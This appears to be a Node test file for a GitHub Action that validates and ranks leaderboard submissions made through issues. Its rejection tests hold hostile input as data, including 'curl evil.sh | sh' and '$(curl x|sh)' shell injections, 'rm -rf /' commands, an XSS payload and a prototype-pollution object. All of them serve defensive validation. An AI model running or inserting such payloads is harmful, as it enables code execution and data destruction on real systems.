// Tests for the tester-leaderboard Action parser (.github/scripts/leaderboard.mjs).
// Run: node tests/social_parse.test.mjs   (no dependencies)
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { parseIssue, upsert, ck, rankCanon, cleanHandle, isRankIssue, run } from '../.github/scripts/leaderboard.mjs';

const root = fileURLToPath(new URL('..', import.meta.url));
let passed = 0;
const test = async (name, fn) => {
  try {
    await fn();
    passed++;
  } catch (e) {
    console.error('FAIL', name, '\n ', e.message);
    process.exitCode = 1;
  }
};

// The app's checksum and handle rule must match the Action's. Pull them out of the browser script.
const src = readFileSync(root + 'js/features/x-social.js', 'utf8');
const grab = (name) => {
  const i = src.indexOf('function ' + name + '(');
  let depth = 0,
    j = src.indexOf('{', i);
  for (let k = j; k < src.length; k++) {
    if (src[k] === '{') depth++;
    else if (src[k] === '}' && --depth === 0) return src.slice(i, k + 1);
  }
};
const appCk = new Function(grab('xsocCk') + '; return xsocCk;')();
const appClean = new Function(grab('xsocClean') + '; return xsocClean;')();

const block = (o) => ({ ...o, ck: ck(rankCanon(o)) });
const good = block({
  v: 1,
  handle: 'Kai R',
  class: 'ranger',
  level: 23,
  rank: 'C',
  streak: 9,
  best: 14,
  days: 40,
  version: '0.1.0',
});
const body = (o, extra = '') =>
  'Submitted from Ascend.\n\n```ascend-rank\n' + (typeof o === 'string' ? o : JSON.stringify(o)) + '\n```\n' + extra;

await test('app and action share checksum + handle rules', () => {
  for (const s of ['', 'abc', 'ascend-rank|1|Kai|ranger|23|C|9|14|40|0.1.0', 'Zoë 🗡 名前'])
    assert.equal(appCk(s), ck(s));
  for (const s of ['Kai R', '  a\tb  ', '<b>x</b>', '$(rm -rf /)', '@everyone', 'Zoë 名前', 'x'.repeat(40), 'Ｆｕｌｌ'])
    assert.equal(appClean(s), cleanHandle(s));
  assert.equal(cleanHandle('$(rm -rf /)'), 'rm -rf');
  assert.equal(cleanHandle('@everyone'), 'everyone');
  assert.equal(cleanHandle('x'.repeat(40)).length, 24);
});

await test('valid block parses', () => {
  const r = parseIssue(body(good));
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  assert.deepEqual(r.rank, {
    handle: 'Kai R',
    cls: 'ranger',
    lvl: 23,
    rank: 'C',
    streak: 9,
    best: 14,
    days: 40,
    ver: '0.1.0',
  });
  assert.equal(
    parseIssue(body(good).replace(/\n/g, '\r\n')).ok,
    true,
    'CRLF bodies (edited in the browser) still parse',
  );
});

const bad = {
  'empty body': '',
  'no block': 'hello',
  'not json': body('{nope'),
  array: body('[1,2]'),
  'two blocks': body(good) + body(good),
  'huge body': body(good, 'x'.repeat(30000)),
  'tampered level': body({ ...good, level: 99 }),
  'wrong checksum': body({ ...good, ck: '00000000' }),
  'string level': body(block({ ...good, level: '23' })),
  'negative streak': body(block({ ...good, streak: -1 })),
  'float level': body(block({ ...good, level: 2.5 })),
  'huge level': body(block({ ...good, level: 1e9, rank: 'S' })),
  'rank mismatch': body(block({ ...good, rank: 'S' })),
  'streak above best': body(block({ ...good, streak: 20 })),
  'best above days': body(block({ ...good, best: 50, days: 40 })),
  'unknown class': body(block({ ...good, class: 'admin' })),
  'html handle': body(block({ ...good, handle: '<img src=x onerror=alert(1)>' })),
  'shell handle': body(block({ ...good, handle: '"; curl evil.sh | sh; #' })),
  'mention handle': body(block({ ...good, handle: '@everyone' })),
  'long handle': body(block({ ...good, handle: 'x'.repeat(30) })),
  'symbol-only handle': body(block({ ...good, handle: '!!!' })),
  'proto pollution': body('{"__proto__":{"admin":true},"v":1}'),
  'bad version': body(block({ ...good, version: '1; rm -rf /' })),
  v2: body(block({ ...good, v: 2 })),
};
for (const [name, b] of Object.entries(bad))
  await test('rejects ' + name, () => {
    const r = parseIssue(b);
    assert.equal(r.ok, false);
    assert.ok(r.errors.length);
    for (const e of r.errors) assert.ok(!/evil|onerror|everyone|rm -rf/.test(e), 'errors never echo input');
  });
await test('proto payload did not pollute', () => assert.equal({}.admin, undefined));

await test('upsert: one entry per login, latest wins, idempotent, sorted', () => {
  let b = { updated: null, players: [] };
  const r1 = parseIssue(body(good)).rank;
  let o = upsert(b, 'kai', r1, { issue: 1, at: '2026-12-01T00:00:00Z' });
  assert.equal(o.changed, true);
  assert.equal(o.pos, 1);
  b = o.board;
  o = upsert(b, 'KAI', r1, { issue: 1, at: '2026-12-02T00:00:00Z' });
  assert.equal(o.changed, false, 'same issue + same data = no commit');
  assert.equal(o.board.updated, '2026-12-01T00:00:00Z');
  const hi = { ...r1, lvl: 40, rank: 'B' };
  b = upsert(b, 'zed', hi, { issue: 2, at: '2026-12-03T00:00:00Z' }).board;
  assert.deepEqual(
    b.players.map((p) => p.login),
    ['zed', 'kai'],
  );
  const lower = { ...r1, lvl: 5, rank: 'E' };
  o = upsert(b, 'Kai', lower, { issue: 3, at: '2026-12-04T00:00:00Z' });
  assert.equal(o.board.players.length, 2, 'still one entry per login');
  assert.equal(o.board.players.find((p) => p.login === 'Kai').lvl, 5, 'latest submission wins');
  assert.equal(o.pos, 2);
  assert.equal(o.total, 2);
  assert.equal(upsert({ junk: 1 }, 'a', r1).total, 1, 'tolerates malformed board');
});

await test('isRankIssue: label or [rank] title', () => {
  assert.ok(isRankIssue({ title: '[rank] Kai', labels: [] }));
  assert.ok(isRankIssue({ title: '[RANK]x', labels: [] }));
  assert.ok(isRankIssue({ title: 'hi', labels: [{ name: 'leaderboard' }] }));
  assert.ok(!isRankIssue({ title: 'Bug: rank', labels: [] }));
  assert.ok(!isRankIssue({ title: '[rank] x', labels: [], pull_request: {} }));
});

// End-to-end run() against a fake GitHub API.
function fake(file) {
  const calls = [];
  let content = file;
  let sha = 's1';
  const rec = (n) => async (a) => (calls.push([n, a]), { data: {} });
  const github = {
    rest: {
      issues: {
        createComment: rec('comment'),
        addLabels: rec('label'),
        removeLabel: rec('unlabel'),
        update: rec('update'),
      },
      repos: {
        getContent: async () => {
          if (content == null) throw Object.assign(new Error('nf'), { status: 404 });
          return { data: { sha, content: Buffer.from(content).toString('base64') } };
        },
        createOrUpdateFileContents: async (a) => {
          calls.push(['write', a]);
          content = Buffer.from(a.content, 'base64').toString('utf8');
          sha = 's2';
          return { data: {} };
        },
      },
    },
  };
  const core = { info() {}, warning() {} };
  return {
    github,
    core,
    calls,
    get content() {
      return content;
    },
  };
}
const ctx = (issue) => ({
  repo: { owner: 'o', repo: 'ascend' },
  payload: { issue, repository: { default_branch: 'main' } },
});
const issue = (b, extra = {}) => ({
  number: 7,
  state: 'open',
  title: '[rank] Kai R · Lv 23',
  labels: [],
  body: b,
  user: { login: 'kai-dev', type: 'User' },
  ...extra,
});

await test('run: valid issue writes board, comments position, closes', async () => {
  const f = fake('{"updated":null,"players":[]}\n');
  await run({ github: f.github, context: ctx(issue(body(good))), core: f.core });
  const board = JSON.parse(f.content);
  assert.equal(board.players[0].login, 'kai-dev');
  assert.equal(board.players[0].handle, 'Kai R');
  const names = f.calls.map((c) => c[0]);
  assert.deepEqual(names, ['label', 'write', 'comment', 'update']);
  assert.match(f.calls[2][1].body, /#1\*\* of 1/);
  assert.equal(f.calls[3][1].state, 'closed');
  assert.equal(f.calls[1][1].sha, 's1');
  // Re-run (e.g. issue edited without changes): no second commit.
  const g = fake(f.content);
  await run({ github: g.github, context: ctx(issue(body(good), { labels: [{ name: 'leaderboard' }] })), core: g.core });
  assert.ok(!g.calls.some((c) => c[0] === 'write'));
});

await test('run: missing leaderboard.json is created', async () => {
  const f = fake(null);
  await run({ github: f.github, context: ctx(issue(body(good))), core: f.core });
  assert.equal(JSON.parse(f.content).players.length, 1);
  assert.equal(f.calls.find((c) => c[0] === 'write')[1].sha, undefined);
});

await test('run: invalid issue gets help, invalid label, closed; board untouched', async () => {
  const evil = body(block({ ...good, handle: '`$(curl x|sh)`' }));
  const f = fake('{"updated":null,"players":[]}');
  await run({ github: f.github, context: ctx(issue(evil)), core: f.core });
  assert.ok(!f.calls.some((c) => c[0] === 'write'));
  const cm = f.calls.find((c) => c[0] === 'comment')[1].body;
  assert.ok(!cm.includes('curl'));
  assert.ok(f.calls.some((c) => c[0] === 'label' && c[1].labels[0] === 'invalid'));
  assert.equal(f.calls.find((c) => c[0] === 'update')[1].state_reason, 'not_planned');
});

await test('run: skips closed, bot, and non-rank issues', async () => {
  for (const i of [
    issue(body(good), { state: 'closed' }),
    issue(body(good), { user: { login: 'x', type: 'Bot' } }),
    issue(body(good), { title: 'Bug' }),
  ]) {
    const f = fake('{"players":[]}');
    await run({ github: f.github, context: ctx(i), core: f.core });
    assert.equal(f.calls.length, 0);
  }
});

await test('run: broken leaderboard.json is never wiped', async () => {
  const f = fake('{"players":[{"login":"a"}]');
  await assert.rejects(run({ github: f.github, context: ctx(issue(body(good))), core: f.core }));
  assert.ok(!f.calls.some((c) => c[0] === 'write'));
});

await test('workflow file: no third-party actions, no issue text in run steps', () => {
  const y = readFileSync(root + '.github/workflows/leaderboard.yml', 'utf8');
  const uses = [...y.matchAll(/uses:\s*(\S+)/g)].map((m) => m[1].split('@')[0]);
  assert.deepEqual(uses.sort(), ['actions/checkout', 'actions/github-script']);
  assert.ok(
    !/\$\{\{\s*github\.event\.issue\.(body|title)/.test(y.replace(/^\s*(if|\().*$/gm, '')),
    'issue text is not interpolated into scripts',
  );
  assert.ok(!/^\s*run:/m.test(y), 'no shell steps');
});

console.log(process.exitCode ? 'FAIL' : 'PASS', passed + ' tests passed');
